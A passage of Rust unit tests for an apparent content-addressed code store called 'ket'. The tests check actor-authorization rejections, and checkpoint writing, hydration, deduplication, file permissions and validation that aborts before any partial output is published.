        .is_ok());
        assert!(ket_crypto::authorize_cosigner(
            &ws.policies["coder-bot"],
            false,
            "release-bot",
            &ws.policies["release-bot"],
            &p_drop,
            "dev",
            false
        )
        .is_err());

        let denied_excise = signed_call(
            &mut ws,
            "ket_excise_actor",
            json!({"actorId": "coder-bot", "requesterId": "qa-bot"}),
            &qa_bot,
        );
        assert_eq!(denied_excise["status"], "security_rejected");
        let allowed_excise = signed_call(
            &mut ws,
            "ket_excise_actor",
            json!({"actorId": "coder-bot", "requesterId": "release-bot"}),
            &release_bot,
        );
        assert_eq!(allowed_excise["ok"], true, "{allowed_excise}");
    }

    #[test]
    fn initial_durable_checkpoint_batch_preserves_objects_pack_parity_permissions_and_validation() {
        use ket_core::{BlobRef, Contract, NodeKind, SemanticNode};

        let store_dir = tempfile::tempdir().unwrap();
        let store = ContentObjectStore::open(store_dir.path()).unwrap();
        let stale_staging = store_dir.path().join(".ket").join(".staging-objects-crashed");
        fs::create_dir_all(&stale_staging).unwrap();
        fs::write(stale_staging.join("partial"), b"incomplete").unwrap();

        let mut nodes = Vec::with_capacity(1024);
        for i in 0..1020u32 {
            nodes.push(SemanticNode {
                id: format!("fn_mod{}_{i}", i / 20),
                module: format!("mod{}", i / 20).into(),
                kind: NodeKind::Function,
                name: format!("fn_{i}"),
                language: "ts".into(),
                file_path: Some(format!("src/mod{}.ts", i / 20).into()),
                directive: None,
                order_rank: Some((i64::from(i) + 1) * 10),
                leading_trivia: None,
                previous_names: vec![],
                exported: true,
                is_default_export: false,
                contract: Contract {
                    signature: format!("export function fn_{i}(): number"),
                    behavior_tags: vec![],
                    signature_spans: vec![],
                },
                body: format!("export function @{{self}}(): number {{ return {i}; }}"),
                edges: vec![],
                external_imports: ket_core::SharedExternalImports::default(),
                symbol_spans: vec![],
                span_indexed: false,
                assumptions: vec![],
                blob_ref: None,
                secret_metadata: None,
                confidentiality: None,
                source_layout: None,
            });
        }
        let shared_legacy_bin = vec![0x00, 0xde, 0xad, 0xbe, 0xef, 0x42];
        let legacy_body = ket_lang::encode_legacy_binary_asset_body(&shared_legacy_bin);
        for idx in 0..2 {
            nodes.push(SemanticNode {
                id: format!("asset_legacy_{idx}"),
                module: "__assets__".into(),
                kind: NodeKind::Asset,
                name: format!("legacy_{idx}.bin"),
                language: "asset".into(),
                file_path: Some(format!("assets/legacy_{idx}.bin").into()),
                directive: None,
                order_rank: Some(idx),
                leading_trivia: None,
                previous_names: vec![],
                exported: false,
                is_default_export: false,
                contract: Contract {
                    signature: format!("asset assets/legacy_{idx}.bin"),
                    behavior_tags: vec![],
                    signature_spans: vec![],
                },
                body: legacy_body.clone(),
                edges: vec![],
                external_imports: ket_core::SharedExternalImports::default(),
                symbol_spans: vec![],
                span_indexed: false,
                assumptions: vec![],
                blob_ref: None,
                secret_metadata: None,
                confidentiality: None,
                source_layout: None,
            });
        }
        let chunk_payload = vec![0x11, 0x22, 0x33, 0x44, 0x55];
        let asset = ket_lang::try_asset_node_with_store(
            "assets/chunked.bin",
            &chunk_payload,
            store.chunk_store(),
            None,
            &ket_lang::StorageCodecRegistry::default(),
        )
        .unwrap();
        let asset_id = asset.id.clone();
        nodes.push(asset);

        let graph = SemanticGraph::new(nodes);
        let stats = store
            .write_named_checkpoint("genesis", "F0", 0, 0, &graph)
            .unwrap();
        assert_eq!(stats.total_nodes, graph.nodes.len());
        assert_eq!(stats.new_blobs_written, graph.nodes.len());
        assert_eq!(stats.deduplicated_blobs, 0);
        assert!(!stale_staging.exists(), "stale staging dir must be swept");
        for entry in fs::read_dir(store_dir.path().join(".ket")).unwrap().flatten() {
            assert!(
                !entry
                    .file_name()
                    .to_string_lossy()
                    .starts_with(".staging-objects-"),
                "no staging dir may remain after checkpoint publication"
            );
        }

        let expected_pack = ket_crypto::schema::encode(&crate::object_store::CheckpointPack {
            merkle_root_hex: graph.merkle_root_hex(),
            nodes: graph
                .nodes
                .values()
                .map(ContentObjectStore::stored_node)
                .collect(),
        })
        .unwrap();
        let actual_pack =
            fs::read_to_string(store_dir.path().join(".ket/checkpoints/genesis.pack")).unwrap();
        assert_eq!(
            actual_pack, expected_pack,
            "batched pack bytes must remain bit-for-bit identical to CheckpointPack encoding"
        );

        let cp = store.load_named_checkpoint("genesis").unwrap().unwrap();
        assert_eq!(cp.node_headers.len(), graph.nodes.len());
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            for header in cp.node_headers.values().take(32) {
                let blob_path = store.blob_path(&header.blob_hash);
                let mode = fs::metadata(&blob_path).unwrap().permissions().mode() & 0o777;
                assert_eq!(mode, 0o600);
            }
        }

        let hydrated_pack = store.hydrate_graph(&cp).unwrap();
        assert_eq!(hydrated_pack.merkle_root_hex(), graph.merkle_root_hex());
        assert_eq!(
            store
                .read_asset_bytes(hydrated_pack.get_node(&asset_id).unwrap())
                .unwrap(),
            chunk_payload
        );
        assert_eq!(
            store
                .read_asset_bytes(hydrated_pack.get_node("asset_legacy_0").unwrap())
                .unwrap(),
            shared_legacy_bin
        );

        fs::remove_file(store_dir.path().join(".ket/checkpoints/genesis.pack")).unwrap();
        let hydrated_blobs = store.hydrate_graph(&cp).unwrap();
        assert_eq!(hydrated_blobs.merkle_root_hex(), graph.merkle_root_hex());
        assert_eq!(
            store
                .read_asset_bytes(hydrated_blobs.get_node("asset_legacy_1").unwrap())
                .unwrap(),
            shared_legacy_bin
        );

        let subset = store
            .hydrate_subset(&cp, &["fn_mod0_0".into(), "asset_legacy_0".into()])
            .unwrap();
        assert_eq!(subset.nodes.len(), 2);

        let dedup_stats = store
            .write_named_checkpoint("genesis", "F0", 0, 0, &graph)
            .unwrap();
        assert_eq!(dedup_stats.new_blobs_written, 0);
        assert_eq!(dedup_stats.deduplicated_blobs, graph.nodes.len());

        let bad_dir = tempfile::tempdir().unwrap();
        let bad_store = ContentObjectStore::open(bad_dir.path()).unwrap();
        let mut bad_graph = SemanticGraph::new(vec![SemanticNode {
            id: "bad_asset".into(),
            module: "__assets__".into(),
            kind: NodeKind::Asset,
            name: "bad.bin".into(),
            language: "asset".into(),
            file_path: Some("bad.bin".into()),
            directive: None,
            order_rank: Some(0),
            leading_trivia: None,
            previous_names: vec![],
            exported: false,
            is_default_export: false,
            contract: Contract {
                signature: "asset bad.bin".into(),
                behavior_tags: vec![],
                signature_spans: vec![],
            },
            body: String::new(),
            edges: vec![],
            external_imports: ket_core::SharedExternalImports::default(),
            symbol_spans: vec![],
            span_indexed: false,
            assumptions: vec![],
            blob_ref: Some(Box::new(BlobRef {
                sha512: "not-a-valid-sha512".into(),
                byte_len: 1,
                media_type: "application/octet-stream".into(),
                codec_id: "raw".into(),
                chunk_manifest: None,
                tree_root: String::new(),
            })),
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
        }]);
        bad_graph.upsert_node(graph.get_node("fn_mod0_0").unwrap().clone());
        assert!(bad_store
            .write_named_checkpoint("genesis", "F0", 0, 0, &bad_graph)
            .is_err());
        assert!(!bad_dir
            .path()
            .join(".ket/checkpoints/genesis.json")
            .exists());
        assert!(!bad_dir
            .path()
            .join(".ket/checkpoints/genesis.pack")
            .exists());
        let obj_entries: Vec<_> = fs::read_dir(bad_dir.path().join(".ket/objects"))
            .unwrap()
            .flatten()
            .filter(|e| e.file_name() != "schema.json")
            .collect();
        assert!(
            obj_entries.is_empty(),
            "validation failure must abort before publishing any object blobs"
        );
    }
}
